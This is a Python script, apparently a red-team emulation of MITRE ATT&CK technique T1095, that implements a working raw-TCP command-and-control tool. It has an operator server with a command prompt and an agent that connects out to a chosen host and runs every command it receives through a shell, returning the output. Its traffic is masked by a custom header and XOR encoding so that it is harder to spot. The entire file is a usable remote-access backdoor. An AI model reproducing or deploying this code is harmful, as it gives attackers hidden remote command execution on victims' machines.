#!/usr/bin/env python3
"""
T1095 – Non-Application Layer Protocol: Raw TCP C2
Operates at the raw socket/TCP level without HTTP/DNS overhead.
Harder to identify as specific C2 protocol vs general encrypted traffic.
"""
import socket, subprocess, sys, threading, struct

MAGIC   = b'\xDE\xAD\xBE\xEF'  # Custom protocol header
KEY     = 0x5A  # Simple XOR key

def xor(data: bytes) -> bytes:
    return bytes([b ^ KEY for b in data])

def send_msg(sock, data: str):
    payload = xor(data.encode())
    header  = MAGIC + struct.pack('>I', len(payload))
    sock.sendall(header + payload)

def recv_msg(sock) -> str:
    hdr = sock.recv(8)
    if len(hdr) < 8: return ""
    magic, length = hdr[:4], struct.unpack('>I', hdr[4:])[0]
    if magic != MAGIC: return ""
    data = b""
    while len(data) < length:
        chunk = sock.recv(min(4096, length - len(data)))
        if not chunk: break
        data += chunk
    return xor(data).decode(errors='replace')

def server(port=6060):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', port)); s.listen(5)
    print(f"[*] Raw TCP C2 server on port {port}")
    while True:
        conn, addr = s.accept()
        print(f"[+] Agent: {addr}")
        while True:
            cmd = input("C2> ").strip()
            if not cmd: continue
            send_msg(conn, cmd)
            if cmd == 'exit': break
            out = recv_msg(conn)
            print(f"[output]\n{out}")
        conn.close()

def agent(host='localhost', port=6060):
    s = socket.socket(); s.connect((host, port))
    print(f"[*] Connected to {host}:{port}")
    while True:
        cmd = recv_msg(s)
        if not cmd or cmd == 'exit': break
        print(f"[exec] {cmd}")
        try:
            out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30).decode(errors='replace')
        except Exception as e: out = str(e)
        send_msg(s, out)
    s.close()

if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'server'
    if mode == 'server': server()
    else: agent(sys.argv[2] if len(sys.argv) > 2 else 'localhost')
